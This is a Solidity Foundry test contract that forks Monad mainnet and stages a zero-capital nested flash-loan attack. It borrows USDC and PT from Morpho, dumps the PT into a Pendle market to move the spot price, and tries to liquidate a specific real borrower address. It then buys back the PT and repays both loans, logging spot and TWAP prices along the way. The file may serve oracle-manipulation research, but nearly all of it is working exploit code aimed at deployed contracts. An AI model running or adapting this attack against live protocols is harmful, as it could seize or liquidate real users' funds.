// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface VmNestedFlash {
    function createSelectFork(string calldata urlOrAlias) external returns (uint256);
    function load(address target,bytes32 slot) external view returns(bytes32);
}
interface IERC20NestedFlash {
    function balanceOf(address) external view returns(uint256);
    function approve(address,uint256) external returns(bool);
    function transfer(address,uint256) external returns(bool);
}
interface IMorphoNestedFlash {
    function flashLoan(address token,uint256 assets,bytes calldata data) external;
    function idToMarketParams(bytes32 id) external view returns(address,address,address,address,uint256);
    function position(bytes32 id,address user) external view returns(uint256,uint128,uint128);
    function market(bytes32 id) external view returns(uint128,uint128,uint128,uint128,uint128,uint128);
    function liquidate(MarketParamsNestedFlash calldata params,address borrower,uint256 seizedAssets,uint256 repaidShares,bytes calldata data) external returns(uint256,uint256);
}
struct MarketParamsNestedFlash { address loanToken; address collateralToken; address oracle; address irm; uint256 lltv; }
interface ISYNestedFlash {
    function deposit(address receiver,address tokenIn,uint256 amountTokenToDeposit,uint256 minSharesOut) external payable returns(uint256);
    function redeem(address receiver,uint256 amountSharesToRedeem,address tokenOut,uint256 minTokenOut,bool burnFromInternalBalance) external returns(uint256);
}
interface ICurveNestedFlash {
    function exchange(int128 i,int128 j,uint256 dx,uint256 minDy) external returns(uint256);
}
interface IPendleMarketNestedFlash {
    function readTokens() external view returns(address,address,address);
    function swapSyForExactPt(address receiver,uint256 exactPtOut,bytes calldata data) external returns(uint256,uint256);
    function swapExactPtForSy(address receiver,uint256 exactPtIn,bytes calldata data) external returns(uint256,uint256);
}
interface IPendleOracleNestedFlash {
    function getPtToAssetRate(address market,uint32 duration) external view returns(uint256);
}

contract PTUSDatNestedFlashAttackFork {
    VmNestedFlash constant vm = VmNestedFlash(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant MORPHO = 0xD5D960E8C380B724a48AC59E2DfF1b2CB4a1eAee;
    address constant USDC = 0x754704Bc059F8C67012fEd69BC8A327a5aafb603;
    address constant USDAT = 0x0Bb150DFa86EA5d7742F07FEfCD8E8edA81D64eF;
    address constant PT = 0xa08A69aB9Dd3B04D0992BC7aFb2c0b907bbdc147;
    address constant CURVE = 0xFd945d71D4E9609a1FAb0aE9c30dA8088E7AEE1E;
    address constant PENDLE_MARKET = 0x88C5D8A908834E44B421CB67aEc9A931782f9538;
    address constant PENDLE_ORACLE = 0x5542be50420E88dd7D5B4a3D488FA6ED82F6DAc2;
    bytes32 constant MARKET_ID = 0x093bd94086b08a013c96dc0776ebf663e9300e742a2c14479211cc35da6c3439;
    address constant TOP_BORROWER = 0x46e449074B7A2287048E8b770cF866Ed6aFD1bd1;

    address internal syToken;
    bool public liquidationSucceeded;
    uint256 public seizedPt;
    uint256 public repaidUsdc;
    uint256 public spotBefore;
    uint256 public spotDuringPtSale;
    uint256 public twapBefore;
    uint256 public twapDuringPtSale;
    uint256 public usdcRecovered;
    uint256 public attackerFinalBalance;
    bool public executionCompleted;
    bytes32 public failureHash;
    uint256 internal targetPtAmount;
    uint256 internal targetBufferUsdc;
    uint256 internal targetOuterUsdc;

    event NestedFlashAttack(
        address indexed borrower,
        uint256 usdcFlashBorrowed,
        uint256 ptFlashBorrowed,
        uint256 ptSoldIntoPendle,
        uint256 spotBefore,
        uint256 spotDuringSale,
        uint256 twapBefore,
        uint256 twapDuringSale,
        bool liquidationSucceeded,
        uint256 seizedPt,
        uint256 repaidUsdc,
        uint256 usdcRecovered,
        uint256 attackerInitialBalance,
        uint256 attackerFinalBalance,
        int256 netPnl,
        bool executionCompleted,
        bytes32 failureHash
    );

    function setUp() public {
        vm.createSelectFork("https://rpc.monad.xyz");
        require(block.chainid == 143,"not Monad mainnet");
        (syToken,,) = IPendleMarketNestedFlash(PENDLE_MARKET).readTokens();
        require(syToken != address(0),"SY missing");
    }

    // Real nested Morpho flash loans: USDC outer liquidity and PT collateral inventory.
    // PT is sold into Pendle, liquidation is attempted while PT is temporarily sold,
    // then the PT loan is repurchased/repaid and the USDC loan is settled.
    // Strict zero-capital test: attacker starts with no USDC, PT, or SY.
    function testNestedFlashLoanAttack25kPT() public { _runNestedAttack(25_000 * 1e6,100 * 1e6,1_000 * 1e6); }
    function testNestedFlashLoanAttack50kPT() public { _runNestedAttack(50_000 * 1e6,250 * 1e6,1_500 * 1e6); }
    function testNestedFlashLoanAttack100kPT() public { _runNestedAttack(100_000 * 1e6,500 * 1e6,2_000 * 1e6); }

    function _runNestedAttack(uint256 ptAmount,uint256 bufferUsdc,uint256 outerAmount) internal {
        targetPtAmount = ptAmount;
        targetBufferUsdc = bufferUsdc;
        targetOuterUsdc = outerAmount;
        uint256 initialUsdc = IERC20NestedFlash(USDC).balanceOf(address(this));
        uint256 initialPt = IERC20NestedFlash(PT).balanceOf(address(this));
        uint256 initialSy = IERC20NestedFlash(syToken).balanceOf(address(this));
        require(initialUsdc == 0 && initialPt == 0 && initialSy == 0,"attacker is not zero-capital");
        uint256 morphoUsdcBefore = IERC20NestedFlash(USDC).balanceOf(MORPHO);
        uint256 morphoPtBefore = IERC20NestedFlash(PT).balanceOf(MORPHO);
        require(morphoUsdcBefore >= outerAmount && morphoPtBefore >= ptAmount,"insufficient Morpho flash liquidity");
        try IMorphoNestedFlash(MORPHO).flashLoan(USDC,outerAmount,abi.encode(uint8(2),TOP_BORROWER)) {
            executionCompleted = true;
        } catch (bytes memory reason) {
            executionCompleted = false;
            failureHash = keccak256(reason);
        }
        attackerFinalBalance = IERC20NestedFlash(USDC).balanceOf(address(this));
        require(IERC20NestedFlash(USDC).balanceOf(MORPHO) == morphoUsdcBefore,"outer USDC flash loan not repaid");
        require(IERC20NestedFlash(PT).balanceOf(MORPHO) == morphoPtBefore,"nested PT flash loan not repaid");
        require(IERC20NestedFlash(PT).balanceOf(address(this)) == 0,"attacker retained PT");
        require(IERC20NestedFlash(syToken).balanceOf(address(this)) == 0,"attacker retained SY");
        if (!executionCompleted) {
            require(attackerFinalBalance == 0,"failed flash transaction changed attacker USDC");
        } else {
            require(twapDuringPtSale == twapBefore,"900s TWAP changed during atomic PT sale");
        }
        emit NestedFlashAttack(
            TOP_BORROWER,outerAmount,ptAmount,ptAmount,spotBefore,spotDuringPtSale,
            twapBefore,twapDuringPtSale,liquidationSucceeded,seizedPt,repaidUsdc,
            usdcRecovered,initialUsdc,attackerFinalBalance,
            int256(attackerFinalBalance)-int256(initialUsdc),executionCompleted,failureHash
        );
    }

    function onMorphoFlashLoan(uint256 assets,bytes calldata data) external {
        require(msg.sender == MORPHO,"callback not from Morpho");
        (uint8 mode,address borrower) = abi.decode(data,(uint8,address));
        if (mode == 2) {
            require(assets == targetOuterUsdc,"unexpected outer USDC amount");
            // Convert a size-scaled USDC buffer into SY for the PT round trip.
            require(assets == targetOuterUsdc,"unexpected outer USDC amount");
            require(IERC20NestedFlash(USDC).approve(CURVE,type(uint256).max),"USDC Curve approval");
            uint256 usdatIn = ICurveNestedFlash(CURVE).exchange(1,0,targetBufferUsdc,0);
            require(IERC20NestedFlash(USDAT).approve(syToken,type(uint256).max),"USDat SY approval");
            uint256 syMinted = ISYNestedFlash(syToken).deposit(address(this),USDAT,usdatIn,0);
            require(syMinted > 0,"SY buffer deposit failed");

            IMorphoNestedFlash(MORPHO).flashLoan(PT,targetPtAmount,abi.encode(uint8(3),borrower));

            uint256 syRemaining = IERC20NestedFlash(syToken).balanceOf(address(this));
            if (syRemaining > 0) {
                uint256 usdatOut = ISYNestedFlash(syToken).redeem(address(this),syRemaining,USDAT,0,false);
                require(IERC20NestedFlash(USDAT).approve(CURVE,type(uint256).max),"USDat Curve exit approval");
                usdcRecovered = ICurveNestedFlash(CURVE).exchange(0,1,usdatOut,0);
            }
            require(IERC20NestedFlash(USDC).approve(MORPHO,assets),"outer repayment approval");
            require(IERC20NestedFlash(USDC).balanceOf(address(this)) >= assets,"outer flash loan not repayable");
        } else if (mode == 3) {
            require(assets == targetPtAmount,"unexpected nested PT amount");
            spotBefore = IPendleOracleNestedFlash(PENDLE_ORACLE).getPtToAssetRate(PENDLE_MARKET,0);
            twapBefore = IPendleOracleNestedFlash(PENDLE_ORACLE).getPtToAssetRate(PENDLE_MARKET,900);

            // Temporarily sell the real PT borrowed from Morpho.
            IPendleMarketNestedFlash(PENDLE_MARKET).swapExactPtForSy(address(this),assets,hex"01");
            spotDuringPtSale = IPendleOracleNestedFlash(PENDLE_ORACLE).getPtToAssetRate(PENDLE_MARKET,0);
            twapDuringPtSale = IPendleOracleNestedFlash(PENDLE_ORACLE).getPtToAssetRate(PENDLE_MARKET,900);

            // Attempt to liquidate a real, high-debt Morpho borrower while spot is moved.
            // The loan-token approval is explicit; Morpho still values collateral via its configured oracle.
            (address loan,address collateral,address oracle,address irm,uint256 lltv) =
                IMorphoNestedFlash(MORPHO).idToMarketParams(MARKET_ID);
            MarketParamsNestedFlash memory params = MarketParamsNestedFlash(loan,collateral,oracle,irm,lltv);
            require(IERC20NestedFlash(USDC).approve(MORPHO,type(uint256).max),"liquidation USDC approval");
            (bool ok,bytes memory result) = MORPHO.call(
                abi.encodeWithSelector(
                    IMorphoNestedFlash.liquidate.selector,
                    params,
                    borrower,
                    targetPtAmount / 100,
                    uint256(0),
                    bytes("")
                )
            );
            if (ok) { /* liquidation settled atomically */ }
            liquidationSucceeded = ok;
            if (ok) {
                (seizedPt,repaidUsdc) = abi.decode(result,(uint256,uint256));
            }

            // If liquidation unexpectedly succeeds, seized PT can repay part of the PT flash loan.
            // Otherwise, the entire PT amount must be bought back from Pendle before callback ends.
            uint256 ptToRepurchase = assets > seizedPt ? assets-seizedPt : 0;
            if (ptToRepurchase > 0) {
                (uint256 sySpent,) = IPendleMarketNestedFlash(PENDLE_MARKET).swapSyForExactPt(address(this),ptToRepurchase,hex"01");
                require(sySpent > 0,"PT buyback failed");
            }
            require(IERC20NestedFlash(PT).approve(MORPHO,assets),"PT flash repayment approval");
        } else {
            revert("unknown nested flash mode");
        }
    }

    function swapCallback(int256 ptToAccount,int256 syToAccount,bytes calldata) external {
        require(msg.sender == PENDLE_MARKET,"not Pendle market");
        if (ptToAccount < 0) require(IERC20NestedFlash(PT).transfer(PENDLE_MARKET,uint256(-ptToAccount)),"PT callback transfer");
        if (syToAccount < 0) require(IERC20NestedFlash(syToken).transfer(PENDLE_MARKET,uint256(-syToAccount)),"SY callback transfer");
    }
}
